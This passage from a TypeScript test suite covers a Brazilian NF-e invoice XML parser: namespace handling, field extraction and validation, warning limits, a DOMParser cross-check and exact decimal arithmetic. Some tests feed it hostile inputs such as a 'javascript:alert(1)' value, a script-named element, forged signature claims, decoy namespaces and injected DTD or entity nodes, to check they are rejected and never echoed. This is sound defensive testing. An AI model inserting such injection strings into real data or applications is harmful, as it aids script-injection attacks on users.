      expect(code(parse(`${DECL}<x:NFe xmlns:x="urn:evil" xmlns="${NS}"><infNFe/></x:NFe>`))).toBe("WRONG_NAMESPACE");
      // Default namespace switched off on the root.
      expect(code(parse(`${DECL}<NFe xmlns=""><infNFe/></NFe>`))).toBe("WRONG_NAMESPACE");
    });

    it("the namespace is resolved, not pattern-matched: any prefix bound to the NF-e namespace works", () => {
      const base = ok(parse(NFE55)).summary;
      const prefixed = NFE55.replace(/<(\/?)(?!\?|!)([A-Za-z])/g, "<$1nfe:$2").replace(/ xmlns="http:\/\/www\.portalfiscal\.inf\.br\/nfe"/g, ` xmlns:nfe="${NS}"`).replace(/<nfe:Signature xmlns=/, "<nfe:Signature xmlns:nfe=");
      expect(prefixed).toContain("<nfe:infNFe ");
      expect(ok(parse(prefixed)).summary).toEqual(base);
      // Declaration after other attributes, single quotes, entity-encoded URI, redundant redeclaration.
      expect(code(parse(`${DECL}<NFe versao="4.00" xmlns='${NS}'>${mini().replace(/^<NFe[^>]*>/, "")}`))).toBe("OK");
      expect(code(parse(doc().replace(`xmlns="${NS}"`, `xmlns="http://www.portalfiscal.inf.br&#47;nfe"`)))).toBe("OK");
      expect(code(parse(doc().replace("<infNFe ", `<infNFe xmlns="${NS}" `)))).toBe("OK");
    });

    it("elements outside the NF-e namespace are invisible to the extractor", () => {
      const evil = (tag: string, body: string) => `<${tag} xmlns="urn:evil">${body}</${tag}>`;
      // A foreign-namespace NFe inside a genuine envelope is not a note.
      expect(code(parse(`${DECL}<nfeProc xmlns="${NS}">${mini({ ns: "urn:evil" })}</nfeProc>`))).toBe("NOT_NFE");
      expect(code(parse(`${DECL}<nfeProc xmlns="${NS}">${mini({ ns: "urn:evil" })}${mini()}</nfeProc>`))).toBe("OK");
      expect(code(parse(`${DECL}<NFe xmlns="${NS}"><infNFe xmlns="urn:evil"><ide><mod>55</mod></ide><det nItem="1"/></infNFe></NFe>`))).toBe("NOT_NFE");
      // Foreign decoys next to the real groups neither override them nor count as duplicates.
      const r = ok(parse(doc({
        ide: "<tpAmb>2</tpAmb>",
        inf: `${evil("ide", "<mod>65</mod><tpAmb>1</tpAmb>")}${evil("emit", "<CPF>11144477735</CPF>")}<x:det xmlns:x="urn:evil" nItem="9"><x:prod><x:vProd>9.99</x:vProd></x:prod></x:det>`,
        prod: `${evil("vProd", "9.99")}${evil("xProd", "DECOY")}`,
        after: `${evil("total", "<ICMSTot><vNF>9.99</vNF></ICMSTot>")}<total><ICMSTot><vNF>1.00</vNF></ICMSTot></total>`,
      })));
      expect(r.summary.model).toBe("55");
      expect(r.summary.tpAmb).toBe("2");
      expect(r.summary.emit.idKind).toBe("NONE");
      expect(r.summary.items).toHaveLength(1);
      expect(r.summary.totals.vNF).toBe("1.00");
      expect(JSON.stringify(r)).not.toMatch(/9\.99|DECOY/);
      // A leaf moved out of the namespace is simply absent.
      expect(ok(parse(doc({ after: `<total><ICMSTot><vNF xmlns="">5.00</vNF></ICMSTot></total>` }))).summary.totals.vNF).toBeNull();
    });

    it("Signature counts only in the XML-DSig namespace", () => {
      expect(ok(parse(NFE55)).summary.signaturePresent).toBe(true);
      expect(ok(parse(doc({ after: "<Signature/>" }))).summary.signaturePresent).toBe(false);
      expect(ok(parse(doc({ after: `<Signature xmlns="urn:evil"/>` }))).summary.signaturePresent).toBe(false);
      expect(ok(parse(doc({ after: `<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"/>` }))).summary.signaturePresent).toBe(false);
      const signed = `${DECL}${mini().replace("</NFe>", `<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"/></NFe>`)}`;
      expect(ok(parse(signed)).summary.signaturePresent).toBe(true);
    });

    it("namespaced attributes are not data and cannot shadow the plain ones", () => {
      const key = "35260699000123000190550010000012341123456780";
      const other = "41260699000123000190650010000012341123456780";
      const r = ok(parse(doc({ infAttrs: ` Id="NFe${key}" x:Id="NFe${other}" x:versao="9.99" xmlns:x="urn:evil"` })));
      expect(r.summary.accessKeyMasked).toBe(maskAccessKey(key));
      expect(r.summary.layoutVersion).toBe("4.00");
      const r2 = ok(parse(doc({ prod: "" }).replace(`<det nItem="1">`, `<det x:nItem="7" xmlns:x="urn:evil">`)));
      expect(r2.summary.items[0].nItem).toBeNull();
      const tree = scanXml(`<a xmlns="urn:a" xmlns:p="urn:p" p:k="1" k="2" xml:lang="pt"><p:b/><c xmlns=""/></a>`, resolveLimits());
      expect(Object.keys(tree.attrs)).toEqual(["k"]);
      expect([tree.ns, tree.children[0].ns, tree.children[1].ns]).toEqual(["urn:a", "urn:p", null]);
    });

    it("namespace well-formedness errors are MALFORMED", () => {
      const bad: [string, string][] = [
        ["unbound element prefix", `<x:NFe xmlns="${NS}"/>`],
        ["unbound attribute prefix", `<NFe xmlns="${NS}" x:a="1"/>`],
        ["prefix used outside the scope that declared it", `<NFe xmlns="${NS}"><a xmlns:x="urn:x"/><x:b/></NFe>`],
        ["prefix undeclared with an empty URI", `<NFe xmlns="${NS}" xmlns:x=""/>`],
        ["xmlns prefix declared", `<NFe xmlns="${NS}" xmlns:xmlns="urn:x"/>`],
        ["xmlns used as element prefix", `<xmlns:NFe xmlns="${NS}"/>`],
        ["xml prefix rebound", `<NFe xmlns="${NS}" xmlns:xml="urn:x"/>`],
        ["xml namespace bound to another prefix", `<NFe xmlns="${NS}" xmlns:x="http://www.w3.org/XML/1998/namespace"/>`],
        ["xmlns namespace as default", `<NFe xmlns="http://www.w3.org/2000/xmlns/"/>`],
        ["two prefixes, same namespace, same attribute", `<NFe xmlns="${NS}" xmlns:p="urn:x" xmlns:q="urn:x" p:a="1" q:a="2"/>`],
        ["duplicate default declaration", `<NFe xmlns="${NS}" xmlns="urn:evil"/>`],
        ["oversized namespace URI", `<NFe xmlns="${NS}${"a".repeat(300)}"/>`],
      ];
      for (const [name, xml] of bad) expect(code(parse(`${DECL}${xml}`)), name).toBe("MALFORMED");
    });

    it("the DOM cross-check sees namespaces too: a parser that reports another namespace is a disagreement or a rejection", () => {
      const relabel = (pred: (el: DomNodeLike) => boolean, ns: string | null) => (el: DomNodeLike) => {
        const walk = (n: DomNodeLike) => {
          if (n.nodeType === 1 && pred(n)) n.namespaceURI = ns;
          for (let k = 0; k < n.childNodes.length; k++) walk(n.childNodes[k]);
        };
        walk(el);
      };
      const run = (m: (el: DomNodeLike) => void) => code(parseNfeXml(NFE55, { crossCheck: fakeDom(undefined, {}, m) }));
      expect(run(relabel(() => true, null))).toBe("WRONG_NAMESPACE");
      expect(run(relabel((n) => n.localName === "infNFe", "urn:evil"))).toBe("NOT_NFE");
      expect(run(relabel((n) => n.localName === "vNF", "urn:evil"))).toBe("PARSER_DISAGREEMENT");
      expect(run(relabel((n) => n.localName === "Signature", NS))).toBe("PARSER_DISAGREEMENT");
      expect(run(relabel((n) => n.localName === "xNome", "urn:evil"))).toBe("OK");
    });
  });
});

// ---------------------------------------------------------------------------
// 6. Extraction and field validation
// ---------------------------------------------------------------------------

describe("extraction — declared values only, as exact strings", () => {
  const r = ok(parse(NFE55));
  const s = r.summary;

  it("header", () => {
    expect(s.model).toBe("55");
    expect(s.layoutVersion).toBe("4.00");
    expect(s.natOp).toBe("VENDA DE PRODUCAO DO ESTABELECIMENTO");
    expect([s.tpNF, s.idDest, s.finNFe, s.indFinal, s.tpAmb]).toEqual(["1", "1", "1", "0", "2"]);
    expect(s.protocolStatus).toBe("100");
  });

  it("items carry the declared tax fields untouched", () => {
    expect(s.items).toHaveLength(2);
    const [a, b] = s.items;
    expect(a).toMatchObject({ nItem: 1, ncm: "94036000", cest: null, cfop: "5101", uCom: "UN", qCom: "100.0000", vUnCom: "600.0000000000", vProd: "60000.00", indTot: "1" });
    expect(a.icms).toEqual({ group: "ICMS00", orig: "0", cst: "00", csosn: null, vBC: "60000.00", pRedBC: null, pICMS: "18.00", vICMS: "10800.00", vICMSST: null, vICMSDeson: null, vFCP: null });
    expect(a.ipi).toEqual({ cst: "50", vBC: "60000.00", pIPI: "9.75", vIPI: "5850.00" });
    expect(a.pis).toEqual({ cst: "01", vBC: "49200.00", pAliq: "1.65", vTrib: "811.80" });
    expect(a.cofins).toEqual({ cst: "01", vBC: "49200.00", pAliq: "7.60", vTrib: "3739.20" });
    expect(a.ibscbs).toMatchObject({ cst: "000", cClassTrib: "000001", vBC: "44649.00", pIBSUF: "0.1000", vIBSUF: "44.65", pIBSMun: "0.0000", vIBSMun: "0.00", vIBS: "44.65", pCBS: "0.9000", vCBS: "401.84" });
    expect(a.issqn).toBeNull();
    expect(a.is).toBeNull();
    expect(a.xProd).toBe(`MESA DE JANTAR & BANCO - PEDIDO CNPJ ${CNPJ_MASK}`);
    expect(b).toMatchObject({ nItem: 2, xProd: "CADEIRA ESTOFADA", ncm: "94016100", vProd: "40000.00" });
  });

  it("values are strings exactly as declared — no number coercion, no rounding", () => {
    const tricky = ok(parse(doc({ prod: "<qCom>0.1000</qCom><vUnCom>0.3000000000</vUnCom>", after: "<total><ICMSTot><vNF>000123.40</vNF><vProd>9999999999999.99</vProd></ICMSTot></total>" })));
    expect(tricky.summary.items[0].qCom).toBe("0.1000");
    expect(tricky.summary.items[0].vUnCom).toBe("0.3000000000");
    expect(tricky.summary.totals.vNF).toBe("000123.40");
    expect(tricky.summary.totals.vProd).toBe("9999999999999.99");
    const walk = (v: unknown, path: string): void => {
      if (typeof v === "number") expect(path).toMatch(/\.nItem$/);
      else if (v && typeof v === "object") for (const [k, x] of Object.entries(v)) walk(x, `${path}.${k}`);
    };
    walk(r.summary, "summary");
  });

  it("totals", () => {
    expect(s.totals).toMatchObject({ vBC: "100000.00", vICMS: "18000.00", vProd: "100000.00", vIPI: "9750.00", vPIS: "1353.00", vCOFINS: "6232.00", vNF: "109750.00", vDesc: "0.00", issqn: null, vIS: null, vNFTot: null });
    expect(s.totals.ibscbs).toEqual({ vBC: "74415.00", vIBS: "74.42", vCBS: "669.73" });
  });

  it("NFC-e 65 / Simples Nacional", () => {
    const n = ok(parse(NFCE65));
    expect(n.summary.model).toBe("65");
    expect(n.summary.items[0].icms).toMatchObject({ group: "ICMSSN102", csosn: "102", cst: null, pICMS: null });
    expect(n.summary.items[0].cest).toBe("0301100");
    expect(n.summary.items[0].xProd).toBe("REFRIGERANTE 2L - CLIENTE [número omitido]");
    expect(n.summary.signaturePresent).toBe(false);
    expect(n.summary.protocolStatus).toBeNull();
    expect(n.warnings.map((w) => w.code).sort()).toEqual(["HOMOLOGATION", "NO_PROTOCOL"]);
  });

  it("accepts every supported envelope and a bare NFe", () => {
    const inner = mini();
    for (const root of ["nfeProc", "procNFe", "enviNFe"]) {
      expect(code(parse(`${DECL}<${root} xmlns="${NS}" versao="4.00">${inner}</${root}>`)), root).toBe("OK");
    }
    expect(code(parse(inner))).toBe("OK");
    expect(code(parse(`${DECL}<nfeProc xmlns="${NS}"><lote>${inner}</lote></nfeProc>`))).toBe("OK");
  });

  it("accepts the XML features a real NF-e may use", () => {
    const xml = `\uFEFF${DECL}<!-- c -->\r\n<n:NFe xmlns:n="${NS}"><n:infNFe versao='4.00'><n:ide><n:mod>55</n:mod><n:natOp><![CDATA[A < B]]> &#38; &#x43;</n:natOp></n:ide>\r\n<n:det nItem="1"><n:prod><n:vProd>1.00</n:vProd></n:prod></n:det></n:infNFe></n:NFe>\r\n<!-- fim -->`;
    const r2 = ok(parse(xml));
    expect(r2.summary.natOp).toBe("A < B & C");
    expect(r2.summary.layoutVersion).toBe("4.00");
    for (const decl of [`<?xml version="1.0"?>`, `<?xml version='1.0' encoding='utf-8'?>`, `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>`, `<?xml version = "1.0" encoding = "utf8" ?>`]) {
      expect(code(parse(`${decl}${mini()}`)), decl).toBe("OK");
    }
    expect(code(parse(`<NFe\n  xmlns = "${NS}"\n><infNFe\tversao="4.00" ><ide ><mod>55</mod></ide ><det nItem = '1' /></infNFe ></NFe >`))).toBe("OK");
  });

  it("ISSQN, Imposto Seletivo and reform totals are read when declared", () => {
    const xml = doc({
      imposto: `<ISSQN><vBC>100.00</vBC><vAliq>5.00</vAliq><vISSQN>5.00</vISSQN><cListServ>01.07</cListServ></ISSQN><IS><CSTIS>000</CSTIS><cClassTribIS>000001</cClassTribIS><vBCIS>100.00</vBCIS><pIS>1.0000</pIS><vIS>1.00</vIS></IS>`,
      after: `<total><ICMSTot><vProd>0.00</vProd></ICMSTot><ISSQNtot><vServ>100.00</vServ><vBC>100.00</vBC><vISS>5.00</vISS><vPIS>0.65</vPIS><vCOFINS>3.00</vCOFINS></ISSQNtot><ISTot><vIS>1.00</vIS></ISTot><vNFTot>101.00</vNFTot></total>`,
    });
    const s2 = ok(parse(xml)).summary;
    expect(s2.items[0].issqn).toEqual({ vBC: "100.00", vAliq: "5.00", vISSQN: "5.00", cListServ: "01.07" });
    expect(s2.items[0].is).toEqual({ cst: "000", cClassTrib: "000001", vBC: "100.00", pIS: "1.0000", vIS: "1.00" });
    expect(s2.totals.issqn).toEqual({ vServ: "100.00", vBC: "100.00", vISS: "5.00", vPIS: "0.65", vCOFINS: "3.00" });
    expect(s2.totals.vIS).toBe("1.00");
    expect(s2.totals.vNFTot).toBe("101.00");
  });
});

describe("field validation — out-of-format values are dropped, never coerced (TM 8.5)", () => {
  const BAD_NUMBERS = ["-1.00", "+1.00", "1e5", "1E5", "1,00", "1.000,00", "1,000.00", "١٢٣", "１２３", "1.", ".5", "0x10", "1.00 x", "1 000.00", "1.00000000000", "1234567890123456", "NaN", "Infinity", "1_000", "1.0.0", "R$ 1.00", "1.00%"];

  it.each(BAD_NUMBERS)("vProd %j is rejected with a warning that names the field only", (bad) => {
    const xml = doc().replace("<vProd>1.00</vProd>", `<vProd>${bad}</vProd>`);
    const r = ok(parse(xml));
    expect(r.summary.items[0].vProd).toBeNull();
    const w = r.warnings.filter((x) => x.code === "FIELD_INVALID");
    expect(w.map((x) => x.field)).toEqual(["det[1].vProd"]);
    expect(w[0].message).not.toContain(bad);
    expect(JSON.stringify(r)).not.toContain(bad);
  });

  it("accepts the numeric shapes the layout uses", () => {
    for (const good of ["0", "0.00", "1", "1.5", "60000.00", "600.0000000000", "9999999999999.99"]) {
      const r = ok(parse(doc().replace("<vProd>1.00</vProd>", `<vProd>${good}</vProd>`)));
      expect(r.summary.items[0].vProd, good).toBe(good);
    }
    // Surrounding whitespace is trimmed; the value is otherwise untouched.
    expect(ok(parse(doc().replace("<vProd>1.00</vProd>", "<vProd>\n  1.00 </vProd>"))).summary.items[0].vProd).toBe("1.00");
  });

  it("code fields are checked against their layout shape", () => {
    const bad: [MiniOpts, string][] = [
      [{ prod: "<NCM>javascript:alert(1)</NCM>" }, "det[1].NCM"],
      [{ prod: "<NCM>9403600</NCM>" }, "det[1].NCM"],
      [{ prod: "<CFOP>8101</CFOP>" }, "det[1].CFOP"],
      [{ prod: "<CFOP>510</CFOP>" }, "det[1].CFOP"],
      [{ prod: "<CEST>123</CEST>" }, "det[1].CEST"],
      [{ prod: "<uCom>UNIDADE</uCom>" }, "det[1].uCom"],
      [{ prod: "<indTot>2</indTot>" }, "det[1].indTot"],
      [{ ide: "<tpNF>2</tpNF>" }, "ide.tpNF"],
      [{ ide: "<idDest>4</idDest>" }, "ide.idDest"],
      [{ ide: "<finNFe>0</finNFe>" }, "ide.finNFe"],
      [{ ide: "<indFinal>x</indFinal>" }, "ide.indFinal"],
      [{ ide: "<tpAmb>3</tpAmb>" }, "ide.tpAmb"],
      [{ inf: "<emit><CRT>9</CRT></emit>" }, "emit.CRT"],
      [{ inf: "<emit><enderEmit><UF>sp</UF></enderEmit></emit>" }, "emit.UF"],
      [{ inf: "<dest><enderDest><UF>SPX</UF></enderDest></dest>" }, "dest.UF"],
      [{ inf: "<dest><indIEDest>3</indIEDest></dest>" }, "dest.indIEDest"],
      [{ imposto: "<ICMS><ICMS00><orig>10</orig></ICMS00></ICMS>" }, "det[1].ICMS.orig"],
      [{ imposto: "<ICMS><ICMS00><CST>0</CST></ICMS00></ICMS>" }, "det[1].ICMS.CST"],
      [{ imposto: "<ICMS><ICMS00><pICMS>18,00</pICMS></ICMS00></ICMS>" }, "det[1].ICMS.pICMS"],
      [{ imposto: "<PIS><PISAliq><pPIS>1,65</pPIS></PISAliq></PIS>" }, "det[1].PIS.pPIS"],
      [{ imposto: "<COFINS><COFINSAliq><vCOFINS>-1</vCOFINS></COFINSAliq></COFINS>" }, "det[1].COFINS.vCOFINS"],
      [{ imposto: "<IPI><IPITrib><pIPI>abc</pIPI></IPITrib></IPI>" }, "det[1].IPI.pIPI"],
      [{ imposto: "<ISSQN><cListServ>0107</cListServ></ISSQN>" }, "det[1].ISSQN.cListServ"],
      [{ imposto: "<IBSCBS><cClassTrib>1</cClassTrib></IBSCBS>" }, "det[1].IBSCBS.cClassTrib"],
      [{ after: "<total><ICMSTot><vNF>1e3</vNF></ICMSTot></total>" }, "total.ICMSTot.vNF"],
    ];
    for (const [opts, field] of bad) {
      const r = ok(parse(doc(opts)));
      const fields = r.warnings.filter((w) => w.code === "FIELD_INVALID").map((w) => w.field);
      expect(fields, field).toEqual([field]);
    }
  });

  it("a bad nItem is nulled and reported", () => {
    for (const n of ["0x1", "1.5", "-1", "1234", "", "um"]) {
      const r = ok(parse(doc().replace('nItem="1"', `nItem="${n}"`)));
      expect(r.summary.items[0].nItem, n).toBeNull();
      expect(r.warnings.map((w) => w.field), n).toContain("det[1].nItem");
    }
    const missing = ok(parse(doc({ dets: "<det><prod><vProd>1.00</vProd></prod></det>" })));
    expect(missing.summary.items[0].nItem).toBeNull();
  });

  it("does not read a value from an element that has child elements", () => {
    const r = ok(parse(doc({ after: "<total><ICMSTot><vNF>1.00<x/></vNF><vProd><b>1.00</b></vProd></ICMSTot></total>" })));
    expect(r.summary.totals.vNF).toBeNull();
    expect(r.summary.totals.vProd).toBeNull();
  });

  it("an ICMS group with a hostile element name is not echoed", () => {
    const r = ok(parse(doc({ imposto: "<ICMS><script-alert-1><CST>00</CST></script-alert-1></ICMS>" })));
    expect(r.summary.items[0].icms!.group).toBeNull();
    expect(JSON.stringify(r)).not.toContain("script");
  });

  it("warnings are capped so a hostile document cannot flood the UI", () => {
    const dets = Array.from({ length: 200 }, (_, i) => `<det nItem="${i + 1}"><prod><NCM>x</NCM><CFOP>y</CFOP><vProd>z</vProd></prod></det>`).join("");
    const r = ok(parse(doc({ dets })));
    expect(r.warnings.filter((w) => w.code === "FIELD_INVALID")).toHaveLength(50);
    for (const w of r.warnings) expect(w.message.length).toBeLessThan(200);
  });

  it("warning fields are paths built by the parser, never document text", () => {
    const xml = NFE55.replace("<pICMS>18.00</pICMS>", "<pICMS>SEGREDO-1</pICMS>").replace("<NCM>94036000</NCM>", "<NCM>SEGREDO-2</NCM>").replace("<UF>SP</UF>", "<UF>SEGREDO-3</UF>");
    const r = ok(parse(xml));
    expect(JSON.stringify(r)).not.toContain("SEGREDO");
    for (const w of r.warnings) if (w.field !== undefined) expect(w.field).toMatch(/^[A-Za-z]+(\[[0-9]+\])?(\.[A-Za-z]+)*$/);
  });
});

describe("the parser states what it cannot vouch for", () => {
  it("signature is reported present and never verified", () => {
    const r = ok(parse(NFE55));
    expect(r.summary.signaturePresent).toBe(true);
    expect(r.summary.signatureVerified).toBe(false);
    expect(r.warnings.map((w) => w.code).sort()).toEqual(["HOMOLOGATION", "SIGNATURE_NOT_VERIFIED"]);
    // signatureVerified is false for every input, including ones that claim otherwise.
    const forged = ok(parse(NFE55.replace("<SignedInfo>", "<signatureVerified>true</signatureVerified><SignedInfo>")));
    expect(forged.summary.signatureVerified).toBe(false);
  });

  it("flags homologation, missing protocol and non-authorised status", () => {
    const codesOf = (xml: string) => ok(parse(xml)).warnings.map((w) => w.code);
    expect(codesOf(doc({ ide: "<tpAmb>2</tpAmb>" }))).toContain("HOMOLOGATION");
    expect(codesOf(doc({ ide: "<tpAmb>1</tpAmb>" }))).not.toContain("HOMOLOGATION");
    expect(codesOf(doc())).toContain("NO_PROTOCOL");
    for (const cStat of ["101", "110", "135", "301", "302", "999"]) {
      expect(codesOf(NFE55.replace("<cStat>100</cStat>", `<cStat>${cStat}</cStat>`)), cStat).toContain("NOT_AUTHORIZED_STATUS");
    }
    for (const cStat of ["100", "150"]) {
      expect(codesOf(NFE55.replace("<cStat>100</cStat>", `<cStat>${cStat}</cStat>`)), cStat).not.toContain("NOT_AUTHORIZED_STATUS");
    }
    const garbled = ok(parse(NFE55.replace("<cStat>100</cStat>", "<cStat>autorizada</cStat>")));
    expect(garbled.summary.protocolStatus).toBeNull();
    expect(garbled.warnings.map((w) => w.code)).toContain("NOT_AUTHORIZED_STATUS");
    expect(JSON.stringify(garbled)).not.toContain("autorizada");
  });

  it("flags declared items that do not add up to the declared total (document-internal only)", () => {
    const off = ok(parse(NFE55.replace("<vProd>100000.00</vProd>", "<vProd>100000.01</vProd>")));
    const w = off.warnings.find((x) => x.code === "TOTAL_MISMATCH")!;
    expect(w.field).toBe("total.ICMSTot.vProd");
    expect(w.message).toContain("100000.00");
    expect(w.message).toContain("100000.01");
    expect(ok(parse(NFE55)).warnings.some((x) => x.code === "TOTAL_MISMATCH")).toBe(false);
    // Items flagged indTot=0 do not compose the total.
    const excluded = NFE55.replace("<vProd>100000.00</vProd>", "<vProd>60000.00</vProd>").replace(/(<det nItem="2">[\s\S]*?)<indTot>1<\/indTot>/, "$1<indTot>0</indTot>");
    expect(ok(parse(excluded)).warnings.some((x) => x.code === "TOTAL_MISMATCH")).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// 7. DOMParser cross-check (C3, C4)
// ---------------------------------------------------------------------------

describe("DOMParser cross-check", () => {
  it("vitest's Node environment has no DOMParser, so 'auto' means scanner only", () => {
    expect((globalThis as { DOMParser?: unknown }).DOMParser).toBeUndefined();
    expect(ok(parseNfeXml(NFE55)).engine).toBe("scanner");
    expect(ok(parseNfeXml(NFE55, { crossCheck: "auto" })).engine).toBe("scanner");
    expect(ok(parseNfeXml(NFE55, { crossCheck: "scanner" })).engine).toBe("scanner");
  });

  it("'auto' picks up a platform DOMParser when one exists, and survives a broken one", () => {
    const g = globalThis as { DOMParser?: unknown };
    const spy = fakeDom();
    try {
      g.DOMParser = function DOMParser() {
        return spy;
      };
      expect(ok(parseNfeXml(NFE55)).engine).toBe("scanner+dom");
      expect(spy.calls).toBe(1);
      g.DOMParser = function DOMParser() {
        throw new Error("blocked");
      };
      expect(ok(parseNfeXml(NFE55)).engine).toBe("scanner");
    } finally {
      delete g.DOMParser;
    }
  });

  it("agrees with the scanner; DOMParser is called once, as application/xml (C3)", () => {
    const spy = fakeDom();
    const r = ok(parseNfeXml(NFE55, { crossCheck: spy }));
    expect(r.engine).toBe("scanner+dom");
    expect(r.summary).toEqual(ok(parse(NFE55)).summary);
    expect(spy.calls).toBe(1);
    expect(spy.mimes).toEqual(["application/xml"]);
  });

  it("DOMParser receives the text the scanner accepted: BOM stripped, line endings normalised", () => {
    const spy = fakeDom();
    ok(parseNfeXml(`\uFEFF${doc().replace(/></g, ">\r\n<")}`, { crossCheck: spy }));
    expect(spy.inputs[0].charCodeAt(0)).not.toBe(0xfeff);
    expect(spy.inputs[0]).not.toContain("\r");
  });

  it("rejects when the two parsers extract different values, without saying which", () => {
    const tamper = (field: string, value: string) => (root: XNode) => visit(root, (n) => {
      if (n.name === field) n.text = value;
    });
    for (const [field, value] of [["vNF", "1.00"], ["CNPJ", ""], ["mod", "65"], ["xProd", "OUTRO"], ["cStat", "999"]] as const) {
      const r = parseNfeXml(NFE55, { crossCheck: fakeDom(tamper(field, value)) });
      expect(r, field).toEqual({ ok: false, error: { code: "PARSER_DISAGREEMENT", message: messageFor("PARSER_DISAGREEMENT") } });
    }
    // A difference in a field that is never extracted is not a disagreement.
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeDom(tamper("xNome", "OUTRO")) }))).toBe("OK");
  });

  it("uses the parsererror element, not the root, as the failure signal (C4)", () => {
    // Root is still a well-formed NFe tree; only getElementsByTagName reports the error.
    const spy = fakeDom(undefined, { getElementsByTagName: (name: string) => (name === "parsererror" ? [{}] : []) });
    expect(code(parseNfeXml(NFE55, { crossCheck: spy }))).toBe("MALFORMED");
  });

  it("maps every DOM-level surprise to a coded rejection", () => {
    const withDoc = (extra: Partial<DomDocumentLike>) => code(parseNfeXml(NFE55, { crossCheck: fakeDom(undefined, extra) }));
    expect(withDoc({ doctype: { name: "NFe" } })).toBe("FORBIDDEN_DTD");
    expect(withDoc({ documentElement: null })).toBe("MALFORMED");
    const node = (nodeType: number): DomNodeLike => ({ nodeType, nodeName: "#x", nodeValue: "v", childNodes: [] });
    const inject = (nodeType: number) => code(parseNfeXml(NFE55, { crossCheck: fakeDom(undefined, {}, (el) => (el.childNodes as DomNodeLike[]).push(node(nodeType))) }));
    expect(inject(7)).toBe("FORBIDDEN_PI");
    expect(inject(5)).toBe("FORBIDDEN_ENTITY");
    expect(inject(10)).toBe("MALFORMED");
    expect(inject(99)).toBe("MALFORMED");
    const prolog = (nodeType: number): DomParserLike => ({
      parseFromString(text) {
        const el = toDom(scanXml(text, resolveLimits()));
        return { doctype: null, documentElement: el, childNodes: [node(nodeType), el], getElementsByTagName: () => [] };
      },
    });
    expect(code(parseNfeXml(NFE55, { crossCheck: prolog(10) }))).toBe("FORBIDDEN_DTD");
    expect(code(parseNfeXml(NFE55, { crossCheck: prolog(7) }))).toBe("FORBIDDEN_PI");
    expect(code(parseNfeXml(NFE55, { crossCheck: { parseFromString: () => null as unknown as DomDocumentLike } }))).toBe("MALFORMED");
  });

  it("a throwing DOMParser cannot leak its message", () => {
    const throwing: DomParserLike = {
      parseFromString() {
        throw new Error("Unexpected entity near <segredo>99000123000190</segredo>");
      },
    };
    const r = parseNfeXml(NFE55, { crossCheck: throwing });
    expect(r).toEqual({ ok: false, error: { code: "MALFORMED", message: messageFor("MALFORMED") } });
  });

  it("applies the same limits to the DOM tree", () => {
    const deep = (el: DomNodeLike) => {
      let cur = el;
      for (let i = 0; i < 40; i++) {
        const next: DomNodeLike = { nodeType: 1, nodeName: "a", localName: "a", childNodes: [], attributes: [] };
        (cur.childNodes as DomNodeLike[]).push(next);
        cur = next;
      }
    };
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeDom(undefined, {}, deep) }))).toBe("LIMIT_DEPTH");
    const wide = (el: DomNodeLike) => {
      el.attributes = Array.from({ length: 40 }, (_, i) => ({ name: `a${i}`, value: "1" }));
    };
    expect(code(parseNfeXml(NFE55, { crossCheck: fakeDom(undefined, {}, wide) }))).toBe("LIMIT_ATTRS");
  });
});

// ---------------------------------------------------------------------------
// 8. Decimal helpers and the facts draft (C10 — not a tax engine)
// ---------------------------------------------------------------------------

describe("decimal helpers — exact, string-based, no floats", () => {
  it("centavo conversion is exact and strict", () => {
    expect(toCentavos("0.10")! + toCentavos("0.20")!).toBe(BigInt(30));
    expect(toCentavos("1")).toBe(BigInt(100));
    expect(toCentavos("1.5")).toBe(BigInt(150));
    expect(toCentavos("9999999999999.99")).toBe(BigInt("999999999999999"));
    // 14+ integer digits are outside the layout's widest amount type (13v2) and are refused.
    expect(toCentavos("10000000000000.00")).toBeNull();
    expect(toCentavos("999999999999999.99")).toBeNull();
    for (const bad of ["1.005", "-1.00", "1,00", "", " 1.00", "1e2", ".5", "1.", "1234567890123456", null, undefined]) expect(toCentavos(bad), String(bad)).toBeNull();
    expect(fromCentavos(BigInt(0))).toBe("0.00");
    expect(fromCentavos(BigInt(5))).toBe("0.05");
    expect(fromCentavos(BigInt(-5))).toBe("-0.05");
    expect(fromCentavos(BigInt(123456))).toBe("1234.56");
    expect(fromCentavos(sumCentavos(["0.10", "0.20", "9999999999999.99"])!)).toBe("10000000000000.29");
    expect(sumCentavos([])).toBe(BigInt(0));
    expect(sumCentavos(["1.00", null])).toBeNull();
    expect(sumCentavos(["1.00", "1.001"])).toBeNull();
    for (const v of ["0.00", "0.01", "19.98", "109750.00"]) expect(fromCentavos(toCentavos(v)!)).toBe(v);
  });

  it("percent to fraction is a pure decimal shift", () => {
    const cases: [string, string][] = [["18.00", "0.18"], ["9.75", "0.0975"], ["1.65", "0.0165"], ["0.65", "0.0065"], ["7.6", "0.076"], ["100", "1.00"], ["0", "0.00"], ["0.1000", "0.001"], ["12.5", "0.125"], ["250.00", "2.50"], ["0.9000", "0.009"], ["5", "0.05"]];
    for (const [pct, frac] of cases) expect(percentToFraction(pct), pct).toBe(frac);
    for (const bad of ["18,00", "-1", "1e1", "", "18%", null, undefined]) expect(percentToFraction(bad), String(bad)).toBeNull();
  });
});

describe("C10 — the facts draft is a pre-fill, not a tax result", () => {
  const s55 = ok(parse(NFE55)).summary;

  it("always requires human confirmation and never infers legal classification", () => {
    const docs = [NFE55, NFCE65, doc(), doc({ imposto: "<IS><CSTIS>000</CSTIS><pIS>1.00</pIS><vIS>1.00</vIS></IS><IBSCBS><gIBSCBS><gCBS><gRed><pRedAliq>60.00</pRedAliq></gRed></gCBS></gIBSCBS></IBSCBS>" })];
    for (const x of docs) {
      const d = draftOracleFacts(ok(parse(x)).summary);
      expect(d.status).toBe("draft_requires_human_confirmation");
      expect(d.facts.lc214_reduction_pct).toBeNull();
      expect(d.facts.selective_tax_category).toBeNull();
      expect(d.unresolved).toEqual(expect.arrayContaining(["lc214_reduction_pct", "selective_tax_category"]));
      expect(Object.keys(d).sort()).toEqual(["basis", "facts", "status", "unresolved"]);
      expect(Object.keys(d.facts).sort()).toEqual(["is_export", "lc214_reduction_pct", "legacy_icms_or_iss_rate", "legacy_ipi_rate", "net_price_ex_tax_brl", "operation_kind", "regime", "selective_tax_category"]);
